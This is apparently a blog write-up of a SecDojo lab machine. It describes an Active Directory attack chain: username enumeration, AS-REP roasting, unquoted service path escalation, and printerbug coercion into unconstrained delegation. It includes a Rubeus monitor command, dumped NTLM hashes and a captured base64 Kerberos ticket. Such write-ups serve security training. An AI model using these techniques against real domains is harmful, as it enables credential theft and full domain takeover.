---
layout: post
title: "nighthawk - SecDojo - Roaster"
date: 2026-10-30
---

## Description

Username guessing from the web app, AS-REP roast, unquoted service path to administrator, then printerbug into unconstrained delegation.

## Enumerating .101

![](/assets/img/secdojo/roaster/01.webp)

![](/assets/img/secdojo/roaster/02.webp)

![](/assets/img/secdojo/roaster/03.webp)
The web app exposes enough naming detail to build a username list.

![](/assets/img/secdojo/roaster/04.webp)
`kerbrute userenum` validates it, and one name survives.

![](/assets/img/secdojo/roaster/05.webp)
That account is AS-REP roastable, and the hash cracks to `Password2008`.

![](/assets/img/secdojo/roaster/06.webp)

**Login rdp**

![](/assets/img/secdojo/roaster/07.webp)

![](/assets/img/secdojo/roaster/08.webp)
Shell as a normal user on `.101`.

## Privilege escalation

![](/assets/img/secdojo/roaster/09.webp)

![](/assets/img/secdojo/roaster/10.webp)
A service binary sits in a path with a space and no quotes — unquoted service path.

![](/assets/img/secdojo/roaster/11.webp)

![](/assets/img/secdojo/roaster/12.webp)
The binpath is rewritten to our payload and the service restarts as `SYSTEM`; a `secretsdump` from there yields the machine hash.

![](/assets/img/secdojo/roaster/13.webp)

```text
DC01\WSRV$:aad3b435b51404eeaad3b435b51404ee:a22a7424887ec4da00c474bc9c5a0c55
```

![](/assets/img/secdojo/roaster/14.webp)
BloodHound flags unconstrained delegation on the DC's machine account — it caches any ticket presented to it.

## Unconstrained delegation → Administrator

![](/assets/img/secdojo/roaster/15.webp)
First, an account with local admin on `.101`, so the coercion has a reason to authenticate to us.

![](/assets/img/secdojo/roaster/16.webp)
RDP back in with that account.

**Trigger printerbug corecion**

![](/assets/img/secdojo/roaster/17.webp)
`printerbug.py` fires the SpoolSample coercion at the DC, which then authenticates outward.

**Fire up rebeus**

```powershell
.\Rubeus.exe monitor /interval:1 /runfor:60 /nowrap /filteruser:DC$
```

![](/assets/img/secdojo/roaster/18.webp)
Rubeus `monitor` filters for `DC$` and catches the TGT as it lands.

```text
doIFdjCCBXKgAwIBBaEDAgEWooIEfTCCBHlhggR1MIIEcaADAgEFoQ8bDVNFQ0RPSk8uTE9DQUyiIjAgoAMCAQKhGTAXGwZrcmJ0Z3QbDVNFQ0RPSk8uTE9DQUyjggQzMIIEL6ADAgESoQMCAQKiggQhBIIEHc23VFZm8XP1zNTokUvVjx9Cev2beEOun5g/Z0TIhCX+Tv2bSIF/cBJyRWRp/+BVXhFvGofBhucglkHVl4Zj+Mb9SGUv0mgF6cZEAmJN0rZ1LEDmv0OkjE+FoRqIOijThoW5kbDTWYGzYL1N+Au+apRk5VaxdhmJIe2NBnPsZkQU4JoKi5mNf0plAjaL0lslge1/YZtsEMVXJW+jvoWdvheAuJAKtHfNzt14lVZGedhS/i+q4BIbOCCcXClYFEMyyzRKkWWoUpdK27K3Lt0g/dyFFUyDdiNVwpWnkpE2IbUqUMqCQCjm5b4d99VZaT6Hpkjh5mQRiEWP0nNTIQ7e5cTaaahIUlSfFNjWEaa7byax4rUq0+SkmALPfpMx4/cJ6TBzygzd7EoIR5USg5Uu4EBOaiMTVR+2hI/KJKuROknGLUmrPAsqUFYpi0RqBwZGFm+DY9qVUUo1QU4fBiEusSbDYyTExCTTM144Cx9AY8NfVD8buaTF5rdR7Jyf23a4Uba6AuAa81D3tqk0JdicdsQcdM89OQmAiDpH/pw3431S3Ft6HpdlvYx3ZWKd0XNnlQY0uSy/rcSpaxiynsM5O3T0L7IVLsPslvcLX+Szjtq6sV9UIQINnWdVoBiJpqEKTuPq2WvJoE9MehQllHR3xwtCh2V8x/Ngt13Np8vfK3JL6O2pxCZSyRqgKn/7v3LN7pR3T7QCTOj4/kBta5ur9rhgjJoatLMSMkK20X4sBeCaPFK45wailoaZB/rFweVbXcel7ROrOr1Dquf1SykdbxGHyBcEjbWYHExJwv/eR0e6BQEWosmZYBjiw5pMjG5rZsKQUrLnEXpqVPZ1NLUp5z4ZtreaBaix7p2itzpfJ8zcd8nSR4e3fRRuLGylaiDcDTtpOVcChCH5uCs+OXhqvPQEm0YfW1ssCJpeEAL1uhlNGyewBqJpI20vvYafPx41Lod8o4lCjBMTrtuSuz9bKZrcFn2P8Zcf/wdD9zIocPgRp587BObMIb9DPcL9T5GNL4b4XZHuOs22l4UqJkPFFQILlL7ipcGOrQAYyUVdVHKlPQdgMpdiZP4prTTH8yzjNFadhjYho+LwsnZ64b4FvBDplUh48Vmciw/Gk7K89SHkv5ATLxVlfU8fHXXi7aUrRR0J89PtGic2NKCD0PIaJvUvHqKYzg74c+aBiE5NvoNnjitFNx7PJZXQuoZmPAVKydjRv+HJ1/ihdZmPxu+1L5AbfnxVaw3KzuWkcPl7vdpZ7Fr8d3WnZLFj8i3yI1BPZ1CjXmBSoeudIKRZPrSX80Y0+hGqexIxTTkQqhjaXkWJhPIJd/aGr75NmdOyYhu/PXEKGGCl4m3qNImmAjBnrVZUoTe0DUpyalJKbLykblglEjigHw709FYr9GmiCaOB5DCB4aADAgEAooHZBIHWfYHTMIHQoIHNMIHKMIHHoCswKaADAgESoSIEILzI2DnG01M2iMnnwejtQEKAWp4uvJdBbqmCVDaE3gZloQ8bDVNFQ0RPSk8uTE9DQUyiEDAOoAMCAQGhBzAFGwNEQySjBwMFAGChAAClERgPMjAyNjExMjgwODUyMDJaphEYDzIwMjYxMTI4MTg1MjAyWqcRGA8yMDI2MTIwNTA4NTIwMlqoDxsNU0VDRE9KTy5MT0NBTKkiMCCgAwIBAqEZMBcbBmtyYnRndBsNU0VDRE9KTy5MT0NBTA==
```

![](/assets/img/secdojo/roaster/19.webp)

**Convert the ticket**

![](/assets/img/secdojo/roaster/20.webp)

**Confirm the ticket is for the target user `'DC$'`**

![](/assets/img/secdojo/roaster/21.webp)

**Export ticket**

![](/assets/img/secdojo/roaster/22.webp)
`Rubeus ptt` on that base64 ticket impersonates the DC, and `secretsdump -k -no-pass` returns the Administrator hash.

```text
Administrator:500:aad3b435b51404eeaad3b435b51404ee:7e3d524a5bd627974637ac04774a36dc
```

## Takeaways

- An AS-REP roastable service account with a weak password is a foothold.
- Unquoted service path in a user-writable directory is `SYSTEM`.
- Unconstrained delegation on a DC machine account plus printerbug is domain admin, no cracking required.
